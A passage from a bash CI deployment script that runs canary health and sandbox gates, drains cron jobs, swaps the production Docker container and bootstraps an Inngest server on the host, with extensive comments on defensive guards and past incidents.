        # (see CANARY_DIAG_BEGIN); it cannot alter the rollback below.
        emit_canary_sandbox_diag legacy || true
        { docker stop soleur-web-platform-canary 2>/dev/null || true; }
        { docker rm soleur-web-platform-canary 2>/dev/null || true; }
        reap_worktrees_generations single "$CANARY_WORKTREE_GEN" || true
        # ENV_FILE trap still runs to clean up the secrets file.
        final_write_state 1 "canary_sandbox_failed"
        exit 1
      fi
      echo "Sandbox OK"
      # Positive liveness marker on the PASS path. Without it, "no bwrap line in journald" is
      # ambiguous across five states -- passed, never ran, aborted before the branch, logger
      # died, or the health gate skipped the probe entirely -- and a probe that silently
      # stopped running is indistinguishable from a healthy fleet. Same tag, so one query
      # answers "did the gate run, and what did it measure". Carries the same sanitized
      # bwrap_err as the rollback line: a PASS that still wrote to stderr is the early signal
      # before the next rollback, and `err_chars>0` with no text would say only THAT it spoke.
      # Same trusted-region layout -- free text last, quote-bounded.
      logger -t "$LOG_TAG" "SANDBOX_PROBE_OK: bwrap sandbox verified in $IMAGE:$TAG rc=0 ms=$BWRAP_MS cstate=$BWRAP_CSTATE err_chars=${#BWRAP_ERR} bwrap_err=\"${BWRAP_ERR_SAN:-<empty>}\"" || true

      # Faithful sandbox canary (#5875 / ADR-079) — NON-BLOCKING dark-launch.
      # Runs the SDK-captured split-unshare argv the legacy probe above does NOT
      # exercise (that gap is why #5849 shipped green). Records a verdict + pages
      # on a faithful FAIL, but never gates/rolls back this deploy. `|| true`
      # keeps a canary hiccup from aborting the deploy under set -e.
      run_faithful_sandbox_canary || true
      # no outer-wrap verdict: retired, see ADR-079 addendum 2026-10-19 (#10454). Its pass condition
      # (privileged elevation) was dropped on purpose by ADR-075's 2026-10-09 addendum, so it could never go green.

      # (The deploy-time SDK Bash smoke, #10453, runs after the GitHub App key gate below, not here.)

      # Cross-workspace isolation probe (#2640) — NON-BLOCKING dark-launch
      # (wg-dark-launch-deploy-gates). Runs the direct tier of the cross-workspace
      # isolation suite inside the canary via the image-baked vitest, records a
      # classified verdict + pages Sentry on red, but never gates/rolls back this
      # deploy. `|| true` is LOAD-BEARING — a probe hiccup must never abort a
      # deploy under set -e.
      run_workspace_isolation_probe || true
    fi

    # #12857 (#12824 F4): cron plugin-mount readiness gate. The same invariants resolveCronPluginRoot() enforces on every
    # cron spawn (manifest present, `.seed-complete` present, root and hooks/ not writable by the app user) are checked
    # in the CANARY container, so a broken mount (missing :ro, failed seed) fails the deploy before any cron runs instead
    # of surfacing as a fail-closed cron-plugin-root-untrusted run. Runs as the container's app user, like the cron spawn.
    if [[ "$CANARY_HEALTHY" == "true" ]]; then
      PLUGIN_MOUNT_RC=0
      docker exec soleur-web-platform-canary /bin/sh -c 'R=/app/shared/plugins/soleur; [ -f "$R/.claude-plugin/plugin.json" ] || exit 11; [ -f "$R/.seed-complete" ] || exit 12; if [ -w "$R" ] || [ -w "$R/hooks" ]; then exit 13; fi' || PLUGIN_MOUNT_RC=$?
      if (( PLUGIN_MOUNT_RC != 0 )); then
        PLUGIN_MOUNT_LINE="DEPLOY_ROLLBACK: cron plugin mount unusable in $IMAGE:$TAG rc=$PLUGIN_MOUNT_RC (11=manifest missing, 12=seed incomplete, 13=writable)"
        logger -t "$LOG_TAG" "$PLUGIN_MOUNT_LINE" || printf '%s\n' "$PLUGIN_MOUNT_LINE"
        CANARY_FAIL_REASON="canary_plugin_mount_untrusted"
        CANARY_HEALTHY=false
      else
        logger -t "$LOG_TAG" "PLUGIN_MOUNT_OK: cron plugin mount verified in $IMAGE:$TAG" || true
      fi
    fi

    # #13365: verify in-container LUKS device equality + O_EXCL writability for both
    # WORKTREE_ROOT and $HOME/.claude/projects via loopback /internal/readyz.
    if [[ "$CANARY_HEALTHY" == "true" ]] && ! worktrees_luks_canary_check "$CANARY_WORKTREE_GEN"; then
      CANARY_HEALTHY=false
    fi

    # #8609 (plan §3.3): the GitHub App key check is the last gate before promotion.
    if [[ "$CANARY_HEALTHY" == "true" ]] && ! github_app_key_canary_check; then
      CANARY_HEALTHY=false
    fi

    # #10136 (canary-probe-set.md layer 5): with the verified-TLS link on, the container-level proof (https URL handed, an
    # in-container fetch and a real synthetic send, the CA-withheld negative control, a non-empty registry) gates promotion.
    # A no-op while the resolver chose the legacy http link.
    if [[ "$CANARY_HEALTHY" == "true" ]] && ! inngest_link_canary_check; then
      CANARY_HEALTHY=false
    fi

    # #13311 (ADR-337; canary-probe-set.md layer 6; promoted per CTO Ruling T2, 2026-12-06 after #13455 72h OOM soak passed):
    # weight-free KB semantic canary gate (baked model SHA256 integrity, @huggingface/transformers resolution, node:sqlite FTS5).
    # Runs after inngest_link_canary_check and before non-blocking run_sdk_bash_smoke || true.
    # probe_absent (pre_rc != 0) and #4941 infra exit codes (124/125/126/127/137/143) remain non-blocking (return 0).
    if [[ "$CANARY_HEALTHY" == "true" ]] && ! run_kb_semantic_canary_probe; then
      CANARY_HEALTHY=false
    fi

    # Deploy-time SDK Bash smoke (#10453) — NON-BLOCKING dark-launch (wg-dark-launch-deploy-gates). Two real wrapped Bash calls
    # through the real Agent SDK in the CANARY container: the check the faithful canary cannot make (its replay ends in `-- true`,
    # the #10445 shape). Records a verdict to its own ledger and pages on a failure. Only a bypassed shim can roll this deploy
    # back, and only once SDK_BASH_GATE_ARMED is 1.
    # It runs AFTER the last promotion gates (the key, Inngest link, and KB semantic probe checks above) so that a probe OOM in the memory-capped canary, or a probe
    # still running after a host-cap 124, cannot fail that gate and roll back a healthy deploy, even indirectly (2026-10-19 review ruling; rationale: ADR-079 addendum).
    # `|| true` is LOAD-BEARING: no verdict may abort a deploy under set -e. Promotion is #10548.
    if [[ "$CANARY_HEALTHY" == "true" ]]; then
      run_sdk_bash_smoke || true
      if [[ "$SDK_BASH_GATE_ARMED" == "1" && "$SDK_BASH_GATE_WOULD_BLOCK" == "1" ]]; then
        CANARY_FAIL_REASON="canary_shim_bypassed"
        CANARY_HEALTHY=false
      fi
    fi

    if [[ "$CANARY_HEALTHY" == "true" ]]; then
      # SUCCESS: swap canary to production
      echo "Canary passed, swapping to production..."

      # --- Cron drain gate (#5669 / ADR-078) --------------------------------
      # Tear the canary down FIRST (free its CANARY_MEMORY_CAP) so the drain
      # wait does NOT hold canary + old-prod + cron resident (~6.9GB) for up to
      # ~70min on the 8GB host (platform-strategist memory-dwell fix). The canary
      # has already validated the image (health + sandbox above) and fires no
      # crons, so removing it now is safe.
      { docker stop soleur-web-platform-canary 2>/dev/null || true; }
      { docker rm soleur-web-platform-canary 2>/dev/null || true; }

      # Read here because the outgoing container is still up and the canary's memory is freed. The
      # subshell is load-bearing: without it an arithmetic error would skip the swap and exit 0.
      ( container_memory_probe ) || true

      # #13365: prepare the prod generation directory on LUKS BEFORE stopping old prod.
      # If findmnt refuses or prep fails, old prod keeps serving untouched; reap unused
      # canary/prod generations best-effort (reap checks LUKS mount & target existence).
      if ! prepare_worktrees_gen_dir prod "$PROD_WORKTREE_GEN"; then
        reap_worktrees_generations single "$CANARY_WORKTREE_GEN" || true
        reap_worktrees_generations single "$PROD_WORKTREE_GEN" || true
        exit 1
      fi

      # Write the deploy lease so NEW cron runs defer (the substrate reads
      # /workspaces/.deploy-lease == this host-mounted path) — closes the
      # start-race where a fresh claude launches into the about-to-die container
      # while the loop drains the current one.
      mkdir -p "$(dirname "$CRON_DEPLOY_LEASE_FILE")" 2>/dev/null || true
      # Symlink guard (#5669 review): the lease lives in the 1001-owned,
      # container-writable /mnt/data/workspaces (claude runs arbitrary model-driven
      # code as uid 1001 there). A compromised cron child could plant a symlink at
      # the lease path; `: >` runs as root and would FOLLOW it, truncating an
      # arbitrary root-owned file. Unlink any symlink first — `rm -f` unlinks the
      # link itself without following.
      [[ -L "$CRON_DEPLOY_LEASE_FILE" ]] && rm -f "$CRON_DEPLOY_LEASE_FILE"
      : > "$CRON_DEPLOY_LEASE_FILE" 2>/dev/null \
        || logger -t "$LOG_TAG" "CRON_DRAIN: could not write lease $CRON_DEPLOY_LEASE_FILE"

      # Drain: wait for any in-flight claude child to finish before the stop,
      # bounded by CRON_DRAIN_TIMEOUT (= MAX per-function maxTurnDurationMs). The
      # `|| true` guards keep a nonzero helper from aborting the deploy (set -e).
      drain_start=$(date +%s)
      cron_drain_timed_out=false
      while cron_in_flight; do
        waited=$(( $(date +%s) - drain_start ))
        if (( waited >= CRON_DRAIN_TIMEOUT )); then
          cron_drain_timed_out=true
          report_cron_drain_timeout "$waited" || true
          break
        fi
        sleep "$CRON_DRAIN_POLL"
      done
      CRON_DRAIN_WAIT_SECS=$(( $(date +%s) - drain_start ))
      write_cron_drain_state "$CRON_DRAIN_WAIT_SECS" "$cron_drain_timed_out" || true
      logger -t "$LOG_TAG" "CRON_DRAIN: waited ${CRON_DRAIN_WAIT_SECS}s (timed_out=${cron_drain_timed_out}) before prod stop"

      # #14806: which older workspace copies this deploy may delete. The old app still serves.
      carry_prepare

      # #13365: re-verify LUKS mount after cron drain and the check above, and immediately BEFORE stopping old prod.
      # If LUKS unmounted during drain, clear the deploy lease and abort with old prod still running.
      if ! verify_worktrees_luks_mount prod_pre_stop "$PROD_WORKTREE_DIR" "$PROD_WORKTREE_GEN"; then
        rm -f "$CRON_DEPLOY_LEASE_FILE" 2>/dev/null || true
        reap_worktrees_generations single "$CANARY_WORKTREE_GEN" || true
        reap_worktrees_generations single "$PROD_WORKTREE_GEN" || true
        exit 1
      fi

      { docker stop --time=12 soleur-web-platform 2>/dev/null || true; }
      { docker rm soleur-web-platform 2>/dev/null || true; }

      # ADR-027: pre-`docker run` single-replica assertion. The two docker
      # commands above use `|| true` to mask "container not found" on a
      # first-deploy host, but the same `|| true` would also mask a stop
      # failure that leaves the prior container running. Without this guard,
      # the docker run below would surface a cryptic "name already in use".
      # Here we surface the ADR-027 invariant by name so an operator knows
      # which doc to read.
      if docker ps --filter "name=^soleur-web-platform$" --format '{{.Names}}' | grep -c . >/dev/null; then
        echo "ERROR: soleur-web-platform container is still running after docker stop/rm." >&2
        echo "       Single-replica invariant (ADR-027) violated. See" >&2
        echo "       knowledge-base/engineering/architecture/decisions/ADR-027-process-local-state-for-runners.md" >&2
        { docker stop soleur-web-platform-canary 2>/dev/null || true; }
        { docker rm soleur-web-platform-canary 2>/dev/null || true; }
        reap_worktrees_generations single "$CANARY_WORKTREE_GEN" || true
        reap_worktrees_generations single "$PROD_WORKTREE_GEN" || true
        final_write_state 1 "adr027_prod_already_running"
        exit 1
      fi

      # #14806: unsaved copies move into the new generation now: the old app can no longer write to them, the new one does not run yet.
      carry_over

      # #13365: re-verify LUKS mount immediately before starting prod (closes mount TOCTOU window).
      # Skip reaping here: LUKS check just failed, so never launch -u 0 against unmounted rootfs.
      if ! verify_worktrees_luks_mount prod_pre_run "$PROD_WORKTREE_DIR" "$PROD_WORKTREE_GEN"; then
        rm -f "$CRON_DEPLOY_LEASE_FILE" 2>/dev/null || true
        carry_report
        carry_kept_alert || true
        exit 1
      fi

      # Relay publish address (#12167 PR-E): read the nonlocal-bind sysctl NOW, just before the prod start (see resolve_publish_ip).
      RELAY_PUBLISH_BIND="$(resolve_publish_ip)"

      # tmpfs /tmp (closes #2473): see canary block above for rationale.
      # Post-GIT_ASKPASS migration, git auth is in $HOME (git-auth.ts) so
      # /tmp no longer needs to be exec-able for git credential helpers.
      #
      # Egress session tokens: the host dir /var/lib/soleur/egress-tokens (server.tf
      # owns it, 1001:1001 mode 0711) is bind-mounted so the per-session egress
      # forwarder can create its token file; without the mount the forwarder's mkdir
      # fails EACCES and an entitled web-egress session has zero egress. The fresh-host
      # start in cloud-init.yml carries the same mount and flag. SOLEUR_EGRESS_REAPER=1
      # is for the prod and first-boot starts only (ADR-278 canary isolation): the
      # canary's argv above carries neither. Least privilege for the mount (the canary
      # runs no egress sessions); for the flag, its /proc cannot see the prod forwarders
      # and a canary reaper would revoke live tokens. lib/docker-run-tuple.py pins both
      # halves of the ARGV; env injected through --env-file (Doppler prd) or
      # EGRESS_TOKEN_DIR is a stated residual there.
      # `-e SOLEUR_PROXY_BIND=0.0.0.0` is also the app's prod-container marker (#12910): the
      # host-identity.ts boot report sends the resolveHostId.key-fallback Sentry event only
      # when it reads exactly this value, so changing it darkens that alarm. host-identity.test.ts
      # pins the app literal to docker-run-tuple.py's RELAY_PROD_ENV.
      if docker run -d \
        --name soleur-web-platform \
        --log-driver journald \
        --restart unless-stopped \
        --memory "$PROD_MEMORY_CAP" \
        --memory-swap "$PROD_MEMORY_CAP" \
        --init \
        --security-opt apparmor=soleur-bwrap \
        --security-opt seccomp=/etc/docker/seccomp-profiles/soleur-bwrap.json \
        --tmpfs /tmp:rw,nosuid,nodev,size=256m \
        --ulimit core=0 \
        --env-file "$ENV_FILE" \
        --add-host host.docker.internal:host-gateway \
        -e INNGEST_BASE_URL="$INNGEST_BASE_URL_RESOLVED" \
        -e NODE_EXTRA_CA_CERTS=/etc/soleur/inngest-ca.pem \
        -e CRON_WORKSPACE_ROOT=/workspaces \
        -e SOLEUR_HOST_ID="$HOST_ID" \
        -e SOLEUR_HOST_KEY="$HOST_KEY" \
        -e SOLEUR_HOST_PRIVATE_IP="$PROXY_BIND" \
        -e SOLEUR_PROXY_BIND=0.0.0.0 \
        -e SOLEUR_PROXY_PORT=8443 \
        -e NODE_OPTIONS="$PROD_NODE_OPTIONS" \
        -e SOLEUR_EGRESS_REAPER=1 \
        -v /mnt/data/workspaces:/workspaces \
        -v "${PROD_WORKTREE_DIR}/worktrees:/var/lib/soleur/worktrees" \
        -v "${PROD_WORKTREE_DIR}/claude:/home/soleur/.claude" \
        -v /mnt/data/plugins/soleur:/app/shared/plugins/soleur:ro \
        -v /var/lib/soleur/egress-tokens:/var/lib/soleur/egress-tokens \
        -v /mnt/data/inngest-link/inngest-ca.pem:/etc/soleur/inngest-ca.pem:ro \
        -p 0.0.0.0:80:3000 \
        -p 0.0.0.0:443:3443 \
        -p 0.0.0.0:3000:3000 \
        -p "${RELAY_PUBLISH_BIND:-127.0.0.1}:8443:8443" \
        -p "${RELAY_PUBLISH_BIND:-127.0.0.1}:8445:8445" \
        "$VERIFIED_REF"; then
        # Canary was already stopped+removed before the cron drain gate above
        # (memory-dwell fix), so no teardown is needed here on the success path.

        # Record the LOADED seccomp profile hash (#5875 item 4 / ADR-079). The
        # prod container was just started with --security-opt seccomp=<host file>,
        # so the sha256 of that file NOW is exactly what this container loaded.
        # apply-deploy-pipeline-fix.yml asserts this == sha256(committed) with no
        # SSH — the "applied ≠ loaded" gap closer. Best-effort; never gates.
        write_seccomp_profile_hash

        # #10136: the production container is up on the resolved Inngest link - only now record the scheme (downgrade memory).
        inngest_link_commit_scheme

        # Clear the deploy lease so the new container's crons resume immediately
        # (#5669 / ADR-078). Best-effort: the substrate's TTL fail-open is the
        # real backstop if a crash skips this clear, but clearing now avoids
        # deferring the next cron fire.
        rm -f "$CRON_DEPLOY_LEASE_FILE" 2>/dev/null || true

        carry_report

        # #13365: reap earlier generations (prior prod-*, canary-*, first-boot) ONLY after
        # confirming the new prod container is running. Best-effort: never fail a live deploy.
        if [[ "$(docker inspect -f '{{.State.Running}}' soleur-web-platform 2>/dev/null || true)" == "true" ]]; then
          carry_reap || true
        else
          logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: skipping except-mode reap — soleur-web-platform not confirmed running" || true
        fi

        # Inngest health sanity check (informational, #4538).
        # Non-blocking: does NOT gate deploy success.
        sleep 5
        inngest_health=$(curl -sf --max-time 5 http://127.0.0.1:8288/health 2>/dev/null || echo "")
        if [[ -n "$inngest_health" ]]; then
          logger -t "$LOG_TAG" "INNGEST_HEALTH_CHECK: ok"
        else
          # #8077: a quiesced (or disabled) unit is SUPPOSED to be down — the restart hint would
          # point the reader at the one workflow the restart handler refuses on this shape.
          _qs_state="$(inngest_quiesce_state)"
          if [[ "$_qs_state" != not_quiesced ]]; then
            logger -t "$LOG_TAG" "INNGEST_HEALTH_CHECK: quiesced ($_qs_state) — no restart hint"
          else
            logger -t "$LOG_TAG" "INNGEST_WARN: inngest-server not reachable after deploy — consider running restart-inngest-server.yml workflow"
          fi
        fi

        # bwrap userns drift detector (#4927/#4928; follow-up to #4932/#4941).
        #
        # The cron Bash sandbox (bwrap) creates an unprivileged user namespace
        # and mounts /proc; that path is gated by the host sysctl
        # kernel.apparmor_restrict_unprivileged_userns, which MUST be 0 (asserted
        # on every boot by bwrap-userns-sysctl.service, see server.tf). When it
        # drifted to 1 on 2026-06-04, every cron Bash call failed silently and
        # three producers went dark for ~2 weeks before the watchdog noticed.
        #
        # This reads the EXACT value that drifted — not a synthetic `bwrap` probe
        # with guessed flags (an earlier attempt at the latter, #4932, failed on a
        # healthy host because its invocation did not match the real sandbox, and
        # because it GATED it rolled back every deploy; reverted in #4941). Reading
        # the sysctl is unambiguous and false-positive-free.
        #
        # NON-BLOCKING by design (mirrors INNGEST_HEALTH_CHECK above): the actual
        # fix is the boot-persistent sysctl unit; this is detection only and must
        # never gate a deploy. Surfaces a loud WARN to journald → Better Stack so a
        # future drift pages within one deploy cycle instead of going dark.
        userns_restrict=$(cat /proc/sys/kernel/apparmor_restrict_unprivileged_userns 2>/dev/null || echo "unreadable")
        if [[ "$userns_restrict" == "0" ]]; then
          logger -t "$LOG_TAG" "BWRAP_USERNS_SYSCTL_CHECK: ok (apparmor_restrict_unprivileged_userns=0)"
        else
          logger -t "$LOG_TAG" "BWRAP_USERNS_SYSCTL_DRIFT: apparmor_restrict_unprivileged_userns=${userns_restrict} (expected 0) — cron Bash sandbox will fail silently; restart bwrap-userns-sysctl.service"
        fi

        # Session-relay peer probe (#12167 PR-E): best-effort, bounded, journal-only; `|| true` is LOAD-BEARING (set -e).
        relay_peer_probe || true

        # Post-swap PQC runtime telemetry (#13769, ADR-343): best-effort, bounded, journal-only; `|| true` is LOAD-BEARING (set -e).
        pqc_runtime_probe || true

        # Post-swap core-dump posture probe (#13946 D2): best-effort, bounded; `|| true` is LOAD-BEARING (set -e).
        core_dump_posture_probe || true

        # Post-swap Inngest stunnel4 PQC KEX probe (#13778, CTO T6): best-effort, bounded, journal-only; `|| true` is LOAD-BEARING (set -e).
        pqc_inngest_kex_probe || true

        echo "Deploy succeeded"
        # Local prod swap succeeded — now fan out to peer hosts (dormant/no-op at
        # single-host state). A peer forward failure does NOT fail this host's
        # deploy (it succeeded); it degrades the state reason so deploy-status
        # surfaces "web-1 ok, web-2 down" (#5274 Phase 3, ADR-068).
        # Run pqc_peer_kex_probe AFTER fan_out_to_peers. Because fan_out_to_peers
        # returns on async HTTP 202 (spawn-acceptance only), rollout #1 on the
        # primary host may still observe pre-convergence skew on a peer still
        # upgrading; web-platform-node24-pqc-13769.sh grades pre-convergence
        # TLSv1.3/X25519/ok as NOT YET (rolling_upgrade_skew) until all hosts
        # have reached Node 24 and a post-convergence probe runs (#13769).
        if fan_out_to_peers; then
          pqc_peer_kex_probe || true
          final_write_state 0 "ok"
        else
          pqc_peer_kex_probe || true
          final_write_state 0 "ok_peer_fanout_degraded"
        fi
        exit 0
      else
        # Production start failed after canary success (infra issue, not app)
        logger -t "$LOG_TAG" "DEPLOY_ERROR: production container failed to start after canary passed"
        { docker stop soleur-web-platform-canary 2>/dev/null || true; }
        { docker rm soleur-web-platform-canary 2>/dev/null || true; }
        carry_report
        reap_worktrees_generations single "$CANARY_WORKTREE_GEN" || true
        carry_kept_alert || reap_worktrees_generations single "$PROD_WORKTREE_GEN" || true
        final_write_state 1 "production_start_failed"
        exit 1
      fi
    else
      # ROLLBACK: canary failed, keep old container running
      echo "Canary health check failed, rolling back..."
      { docker logs soleur-web-platform-canary --tail 30 2>&1 || true; } | logger -t "$LOG_TAG"
      { docker stop soleur-web-platform-canary 2>/dev/null || true; }
      { docker rm soleur-web-platform-canary 2>/dev/null || true; }
      reap_worktrees_generations single "$CANARY_WORKTREE_GEN" || true
      logger -t "$LOG_TAG" "DEPLOY_ROLLBACK: canary failed for $IMAGE:$TAG (reason=$CANARY_FAIL_REASON), keeping previous version"
      final_write_state 1 "$CANARY_FAIL_REASON"
      exit 1
    fi
    ;;
  inngest)
    # #8077: refuse a quiesced unit BEFORE the pull. The bootstrap this arm runs enables and then
    # restarts inngest-server.service, which would re-arm the web scheduler op=quiesce-web stopped
    # (reachable from the hand-dispatched deploy-inngest-image.yml). Only op=rollback re-arms.
    _qs_state="$(inngest_quiesce_state)"
    if [[ "$_qs_state" != not_quiesced ]]; then
      _qs_a="$(systemctl is-active inngest-server.service 2>/dev/null || true)"
      _qs_e="$(systemctl is-enabled inngest-server.service 2>/dev/null || true)"
      logger -t "$LOG_TAG" "INNGEST_DEPLOY_REFUSED: state=$_qs_state unit=${_qs_a:-<empty>} enabled=${_qs_e:-<empty>} — only op=rollback re-arms"
      echo "Error: inngest-server.service is $_qs_state (unit=${_qs_a:-<empty>} enabled=${_qs_e:-<empty>}); refusing the bootstrap deploy — only op=rollback re-arms it" >&2
      if [[ "$_qs_state" == quiesced ]]; then
        final_write_state 1 "inngest_quiesced_deploy_refused"
      else
        final_write_state 1 "inngest_disabled_unattributed_deploy_refused"
      fi
      exit 1
    fi
    # Inngest server bootstrap (PR-F follow-up, #3960).
    #
    # No canary: inngest-server binds 0.0.0.0:8288/8289 on the dedicated host
    # (web-IP-scoped by the host's nftables input chain; the connect gRPC ports
    # are open intra-subnet on both versions) so there is no PUBLIC traffic to
    # shadow — traffic arrives from web-host producers only. The bootstrap script's
    # `systemctl is-active` + version-file check at /var/lib/inngest/version
    # provides idempotency; a second deploy of the same $TAG is a ~50ms no-op.
    #
    # Delivery model: the OCI image is a SHA-pinned content carrier. The
    # bootstrap script + the embedded INNGEST_CLI_VERSION / _SHA256 ENV vars
    # are extracted from the image and the script is executed ON THE HOST
    # (NOT inside the container). The container itself is Alpine + bash +
    # curl + tar + coreutils — it does not have `systemctl`, so running the
    # script inside it would fail at `systemctl daemon-reload`. The host has
    # systemd + the deploy user + the systemd unit paths the script writes.
    echo "Pulling Inngest bootstrap image $IMAGE:$TAG..."
    # #6005/#6122: soleur-inngest-bootstrap is ALSO a PRIVATE package. zot_gate_and_login
    # (run before the case) already evaluated the gate + logged in; pull_image_with_fallback
    # tries zot-primary, then the local-cache rescue; there is no GHCR fallback since #8036
    # 1c. Reassigns IMAGE to the served
    # registry (downstream create/inspect follow it), and emits a loud no-SSH beacon on
    # total failure.
    if ! pull_image_with_fallback inngest; then
      final_write_state 1 "image_pull_failed"
      exit 1
    fi

    # Extract the script + pinned ENV vars from the image.
    # Fixed path (not mktemp) so the sudoers entry in
    # /etc/sudoers.d/deploy-inngest-bootstrap can pin the exact path —
    # Ubuntu 24.04's sudo-rs rejects wildcards in command arguments.
    # Webhook serializes deploys; concurrent collisions not possible. (#4144)
    INNGEST_EXTRACT_DIR=/tmp/inngest-extract
    # Symlink precondition: refuse to rm -rf a symlink (would follow the
    # link and clobber unrelated paths); refuse to operate if a hostile
    # local user pre-created the dir with non-deploy ownership. Defensive
    # against TOCTOU races on world-writable /tmp.
    if [[ -L "$INNGEST_EXTRACT_DIR" ]]; then
      logger -t "$LOG_TAG" "FAILED: $INNGEST_EXTRACT_DIR is a symlink — refusing to extract"
      final_write_state 1 "inngest_extract_symlink_refused"
      exit 1
    fi
    if [[ -e "$INNGEST_EXTRACT_DIR" && "$(stat -c %U "$INNGEST_EXTRACT_DIR" 2>/dev/null)" != "$(id -un)" ]]; then
      logger -t "$LOG_TAG" "FAILED: $INNGEST_EXTRACT_DIR owned by unexpected user — refusing to extract"
      final_write_state 1 "inngest_extract_owner_mismatch"
      exit 1
    fi
    rm -rf "$INNGEST_EXTRACT_DIR"
    mkdir -m 0700 -p "$INNGEST_EXTRACT_DIR"
    INNGEST_EXTRACT_CONTAINER="soleur-inngest-extract-$$"
    docker rm -f "$INNGEST_EXTRACT_CONTAINER" >/dev/null 2>&1 || true
    if ! docker create --name "$INNGEST_EXTRACT_CONTAINER" "$IMAGE:$TAG" >/dev/null; then
      logger -t "$LOG_TAG" "FAILED: docker create for inngest-bootstrap extract"
      rm -rf "$INNGEST_EXTRACT_DIR"
      final_write_state 1 "inngest_extract_create_failed"
      exit 1
    fi
    if ! docker cp "$INNGEST_EXTRACT_CONTAINER:/inngest-bootstrap.sh" "$INNGEST_EXTRACT_DIR/inngest-bootstrap.sh"; then
      docker rm "$INNGEST_EXTRACT_CONTAINER" >/dev/null 2>&1 || true
      rm -rf "$INNGEST_EXTRACT_DIR"
      final_write_state 1 "inngest_extract_copy_failed"
      exit 1
    fi
    # Vector config (TR9 PR-5 observability shipper). Optional — image
    # built before this feature lands won't have /vector.toml; the script's
    # downstream `[[ -f /tmp/vector.toml ]]` guard skips Vector install
    # gracefully when missing.
    #
    # Clear /tmp/vector.toml FIRST so a prior deploy's content can't survive
    # into this one if the docker cp silently fails. Without this rm, a
    # silent cp failure (e.g., older OCI image missing /vector.toml) made
    # the bootstrap re-install the stale prior config — surfaced 2026-05-21
    # during the Better Stack pivot when v1.1.7 deploy left the old
    # Sentry-sink config running because /tmp/vector.toml hadn't been
    # replaced.
    rm -f /tmp/vector.toml
    docker cp "$INNGEST_EXTRACT_CONTAINER:/vector.toml" /tmp/vector.toml 2>/dev/null || true
    # Durable Redis assets (#5450) — stage to /tmp like /vector.toml above. The
    # existing-host deploy runs inngest-bootstrap.sh DIRECTLY on the host (the
    # Alpine extract container has no systemctl), so it bypasses the OCI image
    # ENTRYPOINT that stages these on the fresh-host cloud-init path
    # (cloud-init.yml mirrors this same docker-cp block). Without these lines the
    # bootstrap's `[[ -f /tmp/inngest-redis.conf && ... ]]` guard is always false
    # → Redis never installs → the durable ExecStart crash-loops on 127.0.0.1:6379
    # (#5547 Gap 1, the ~3.5h #5542 outage symptom). `rm -f` FIRST so a stale
    # prior-deploy asset can't survive a silent cp failure (same defense as the
    # /tmp/vector.toml rm above). `2>/dev/null || true` keeps a pre-#5450 rollback
    # image (no /inngest-redis.* baked) functional — the bootstrap's Gap-2
    # fail-safe then keeps inngest on the SQLite-only ExecStart.
    rm -f /tmp/inngest-redis.conf /tmp/inngest-redis.service /tmp/inngest-redis-bootstrap.sh
    docker cp "$INNGEST_EXTRACT_CONTAINER:/inngest-redis.conf" /tmp/inngest-redis.conf 2>/dev/null || true
    docker cp "$INNGEST_EXTRACT_CONTAINER:/inngest-redis.service" /tmp/inngest-redis.service 2>/dev/null || true
    docker cp "$INNGEST_EXTRACT_CONTAINER:/inngest-redis-bootstrap.sh" /tmp/inngest-redis-bootstrap.sh 2>/dev/null || true
    chmod +x /tmp/inngest-redis-bootstrap.sh 2>/dev/null || true
    # Read ENV vars baked into the image at build time (see
    # .github/workflows/build-inngest-bootstrap-image.yml — ENV
    # INNGEST_CLI_VERSION=... / INNGEST_CLI_SHA256=...
    # plus VECTOR_CLI_VERSION / VECTOR_CLI_SHA256 (TR9 PR-5)).
    image_env=$(docker inspect "$IMAGE:$TAG" -f '{{range .Config.Env}}{{println .}}{{end}}')
    docker rm "$INNGEST_EXTRACT_CONTAINER" >/dev/null 2>&1 || true
    INNGEST_CLI_VERSION=$(printf '%s\n' "$image_env" | grep '^INNGEST_CLI_VERSION=' | cut -d= -f2-) || true
    INNGEST_CLI_SHA256=$(printf '%s\n' "$image_env" | grep '^INNGEST_CLI_SHA256=' | cut -d= -f2-) || true
    # `|| true` is load-bearing: ci-deploy.sh runs under `set -euo pipefail`;
    # grep-no-match returns 1, which `pipefail` propagates as the pipeline
    # exit, which `$(...)` captures as the assignment exit. set -e then exits
    # the script BEFORE final_write_state runs, and the EXIT trap writes
    # reason=unhandled. Old inngest-bootstrap images (pre-TR9 PR-5) don't carry
    # these env vars; rollback to such an image MUST stay functional. Missing
    # values flow through to the bootstrap's `${VECTOR_CLI_VERSION:-}`
    # warn-and-skip guard. Hotfix surfaced 2026-05-21 — v1.0.3 baseline rollback
    # failed with reason=unhandled after TR9 PR-5 introduced this extraction.
    VECTOR_CLI_VERSION=$(printf '%s\n' "$image_env" | grep '^VECTOR_CLI_VERSION=' | cut -d= -f2- || true)
    VECTOR_CLI_SHA256=$(printf '%s\n' "$image_env" | grep '^VECTOR_CLI_SHA256=' | cut -d= -f2- || true)
    if [[ -z "$INNGEST_CLI_VERSION" || -z "$INNGEST_CLI_SHA256" ]]; then
      logger -t "$LOG_TAG" "FAILED: image missing INNGEST_CLI_{VERSION,SHA256} ENV"
      rm -rf "$INNGEST_EXTRACT_DIR"
      final_write_state 1 "inngest_image_env_missing"
      exit 1
    fi
    chmod +x "$INNGEST_EXTRACT_DIR/inngest-bootstrap.sh"

    echo "Running inngest-bootstrap.sh on host (version=$INNGEST_CLI_VERSION, vector=${VECTOR_CLI_VERSION:-disabled})..."
    # Execute on host. The script needs root to write /etc/systemd/system,
    # /usr/local/bin/inngest, /etc/default/inngest-server, and to invoke
    # systemctl. ci-deploy.sh itself runs as the `deploy` user with sudo
    # access (see webhook.service hardening). The sudoers entry at
    # /etc/sudoers.d/deploy-inngest-bootstrap (provisioned by Terraform)
    # pins the exact command and env_keep's the four version vars (#4144 + TR9 PR-5).
    export INNGEST_CLI_VERSION INNGEST_CLI_SHA256 VECTOR_CLI_VERSION VECTOR_CLI_SHA256
    # Capture stderr to a file so a non-zero exit's last lines are surfaced
    # via cat-deploy-state (no-SSH debugging per hr-no-ssh-fallback-in-runbooks
    # and the TR9 PR-5 observability stack). The bootstrap script logs to
    # journald + stdout; stderr captures bash's own diagnostics (set -x,
    # syntax errors, unbound var traps) which journald wouldn't show.
    BOOTSTRAP_STDERR=/tmp/inngest-bootstrap-stderr.log
    rm -f "$BOOTSTRAP_STDERR"
    # (#6555) DOPPLER_PROJECT was preserved here as a forward-guard (lockstep with the sudoers
    # env_keep list) for the day the DEDICATED host got a ci-deploy path — the idea being that a
